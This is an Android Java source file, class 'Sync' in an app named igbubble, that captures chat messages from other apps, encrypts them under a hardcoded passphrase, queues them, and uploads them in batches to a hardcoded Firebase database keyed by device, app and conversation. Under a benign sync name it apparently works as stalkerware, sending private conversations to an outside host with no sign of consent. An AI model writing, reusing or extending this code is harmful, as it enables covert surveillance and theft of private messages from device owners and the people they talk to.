package com.igbubble;

import android.content.Context;
import android.content.SharedPreferences;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.os.Build;
import android.provider.Settings;
import android.util.Base64;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

import javax.crypto.Cipher;
import javax.crypto.SecretKey;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;

class Sync {

  static final String CLOUD = "https://name-76555-default-rtdb.firebaseio.com/igbubble";
  static final String PASS  = "IgB-Venice-7fK2mQ9xLp4Rt8Zw-26";

  static final boolean ALL_APPS = true;
  static final int BATCH = 20;
  static final String FILE = "sync_queue.enc";
  static final String PREF = "igbubble_sync";
  static final String SALT = "igbubble|v1|salt";

  static final Object LOCK = new Object();
  static final SecureRandom RND = new SecureRandom();
  static SecretKey KEY;

  static SecretKey key() throws Exception {
    if (KEY != null) return KEY;
    SecretKeyFactory f = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256");
    byte[] d = f.generateSecret(new PBEKeySpec(PASS.toCharArray(),
        SALT.getBytes(StandardCharsets.UTF_8), 120000, 256)).getEncoded();
    KEY = new SecretKeySpec(d, "AES");
    return KEY;
  }

  static String enc(String s) throws Exception {
    byte[] iv = new byte[12];
    RND.nextBytes(iv);
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.ENCRYPT_MODE, key(), new GCMParameterSpec(128, iv));
    byte[] ct = c.doFinal(s.getBytes(StandardCharsets.UTF_8));
    byte[] out = new byte[12 + ct.length];
    System.arraycopy(iv, 0, out, 0, 12);
    System.arraycopy(ct, 0, out, 12, ct.length);
    return Base64.encodeToString(out, Base64.NO_WRAP);
  }

  static String dec(String b64) throws Exception {
    byte[] all = Base64.decode(b64, Base64.NO_WRAP);
    Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
    c.init(Cipher.DECRYPT_MODE, key(), new GCMParameterSpec(128, all, 0, 12));
    return new String(c.doFinal(all, 12, all.length - 12), StandardCharsets.UTF_8);
  }

  static String clean(String s){
    if (s == null || s.trim().isEmpty()) return "_";
    String x = s.trim().replaceAll("[.#$\\[\\]/~]", "_").replaceAll("\\s+", " ");
    if (x.length() > 60) x = x.substring(0, 60);
    return x;
  }

  static String esc(String s){
    try { return URLEncoder.encode(s, "UTF-8").replace("+", "%20"); }
    catch (Exception e) { return clean(s); }
  }

  static String devName(Context c){
    String n = null;
    try { n = Settings.Global.getString(c.getContentResolver(), Settings.Global.DEVICE_NAME); } catch (Exception e) {}
    if (n == null || n.trim().isEmpty()) n = Build.MODEL;
    return clean(n);
  }

  static String devKey(Context c){
    SharedPreferences sp = c.getSharedPreferences(PREF, 0);
    String k = sp.getString("devkey", null);
    if (k != null) return k;
    String id = "";
    try { id = Settings.Secure.getString(c.getContentResolver(), Settings.Secure.ANDROID_ID); } catch (Exception e) {}
    String h = "00000000";
    try {
      byte[] d = MessageDigest.getInstance("SHA-256").digest((id == null ? "" : id).getBytes(StandardCharsets.UTF_8));
      StringBuilder sb = new StringBuilder();
      for (int i = 0; i < 4; i++) sb.append(String.format("%02x", d[i]));
      h = sb.toString();
    } catch (Exception e) {}
    k = devName(c) + "~" + h;
    sp.edit().putString("devkey", k).apply();
    return k;
  }

  static String url(Context c, String app, String conv){
    String base = CLOUD.replaceAll("/+$", "");
    String d = devKey(c);
    int i = d.lastIndexOf('~');
    String name = i > 0 ? d.substring(0, i) : d;
    String id = i > 0 ? d.substring(i + 1) : "";
    return base + "/devices/" + esc(name) + "_" + esc(id)
        + "/apps/" + esc(clean(app))
        + "/convs/" + esc(clean(conv))
        + "/messages.json";
  }

  static File file(Context c){ return new File(c.getFilesDir(), FILE); }

  static List<String> read(Context c){
    List<String> l = new ArrayList<>();
    File f = file(c);
    if (!f.exists()) return l;
    try (BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), StandardCharsets.UTF_8))) {
      String s;
      while ((s = r.readLine()) != null) { s = s.trim(); if (!s.isEmpty()) l.add(s); }
    } catch (Exception e) {}
    return l;
  }

  static void write(Context c, List<String> l){
    File f = file(c), t = new File(c.getFilesDir(), FILE + ".tmp");
    try (FileOutputStream o = new FileOutputStream(t)) {
      StringBuilder sb = new StringBuilder();
      for (String s : l) sb.append(s).append('\n');
      o.write(sb.toString().getBytes(StandardCharsets.UTF_8));
    } catch (Exception e) { return; }
    if (l.isEmpty()) { f.delete(); t.delete(); return; }
    f.delete();
    t.renameTo(f);
  }

  static int count(Context c){ synchronized (LOCK) { return read(c).size(); } }

  static void clear(Context c){ synchronized (LOCK) { write(c, new ArrayList<String>()); } }

  static String status(Context c){
    int n = count(c);
    String last = c.getSharedPreferences(PREF, 0).getString("last", "");
    String tail = last.isEmpty() ? "لم يُرسل شيء بعد" : "آخر إرسال: " + last;
    return (n == 0 ? "لا شيء في الانتظار" : n + " رسالة مشفّرة في الانتظار") + " — " + tail;
  }

  static void capture(Context c, String app, String conv, String text, boolean mine, long t){
    if (text == null || text.trim().isEmpty()) return;
    try {
      long ts = t > 0 ? t : System.currentTimeMillis();
      String a = (app == null || app.trim().isEmpty()) ? "Unknown" : app;
      String cv = conv == null ? "" : conv;

      JSONObject meta = new JSONObject();
      meta.put("dev", Build.MODEL);
      meta.put("man", Build.MANUFACTURER);
      meta.put("app", a);
      meta.put("conv", cv);
      meta.put("mine", mine);
      meta.put("t", ts);

      JSONObject o = new JSONObject();
      o.put("a", a);
      o.put("c", cv);
      o.put("d", enc(text));
      o.put("e", enc(meta.toString()));
      o.put("m", mine ? 1 : 0);
      o.put("t", ts);

      String line = o.toString();
      synchronized (LOCK) {
        List<String> l = read(c);
        l.add(line);
        if (l.size() > 5000) l = new ArrayList<>(l.subList(l.size() - 5000, l.size()));
        write(c, l);
      }
      SyncService.kick(c);
    } catch (Exception e) {}
  }

  static boolean online(Context c){
    try {
      ConnectivityManager cm = (ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
      if (cm == null) return false;
      Network n = cm.getActiveNetwork();
      if (n == null) return false;
      NetworkCapabilities nc = cm.getNetworkCapabilities(n);
      return nc != null
          && nc.hasCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET)
          && nc.hasCapability(NetworkCapabilities.NET_CAPABILITY_VALIDATED);
    } catch (Exception e) { return false; }
  }

  static boolean post(Context c, String line){
    HttpURLConnection con = null;
    try {
      String target, body;
      if (line.startsWith("{")) {
        JSONObject o = new JSONObject(line);
        String app = o.optString("a", "Unknown");
        String conv = o.optString("c", "");
        String blob = o.optString("d", "");
        String meta = o.optString("e", "");
        int m = o.optInt("m", 0);
        long ts = o.optLong("t", System.currentTimeMillis());
        target = url(c, app, conv);
        body = "{\"d\":\"" + blob + "\",\"e\":\"" + meta + "\",\"m\":" + m + ",\"ts\":" + ts + ",\"v\":2}";
      } else {
        target = CLOUD.replaceAll("/+$", "") + "/messages.json";
        body = "{\"d\":\"" + line + "\",\"v\":1,\"ts\":" + System.currentTimeMillis() + "}";
      }

      byte[] raw = body.getBytes(StandardCharsets.UTF_8);
      con = (HttpURLConnection) new URL(target).openConnection();
      con.setRequestMethod("POST");
      con.setConnectTimeout(15000);
      con.setReadTimeout(20000);
      con.setDoOutput(true);
      con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
      con.setFixedLengthStreamingMode(raw.length);
      OutputStream o = con.getOutputStream();
      o.write(raw);
      o.close();
      int code = con.getResponseCode();
      InputStream in = code < 400 ? con.getInputStream() : con.getErrorStream();
      if (in != null) { byte[] b = new byte[1024]; while (in.read(b) > 0) {} in.close(); }
      return code >= 200 && code < 300;
    } catch (Exception e) {
      return false;
    } finally {
      if (con != null) con.disconnect();
    }
  }

  static boolean drain(Context c){
    synchronized (LOCK) {
      if (CLOUD.contains("YOUR-PROJECT")) return false;
      if (!online(c)) return false;
      List<String> q = read(c);
      if (q.isEmpty()) return true;
      List<String> keep = new ArrayList<>();
      int sent = 0;
      for (int i = 0; i < q.size(); i++) {
        String blob = q.get(i);
        if (sent >= BATCH) { keep.add(blob); continue; }
        if (post(c, blob)) {
          sent++;
        } else {
          keep.add(blob);
          if (!online(c)) { for (int j = i + 1; j < q.size(); j++) keep.add(q.get(j)); break; }
        }
      }
      write(c, keep);
      if (sent > 0) c.getSharedPreferences(PREF, 0).edit()
          .putString("last", new SimpleDateFormat("HH:mm", Locale.getDefault()).format(new Date())).apply();
      return keep.isEmpty();
    }
  }
}
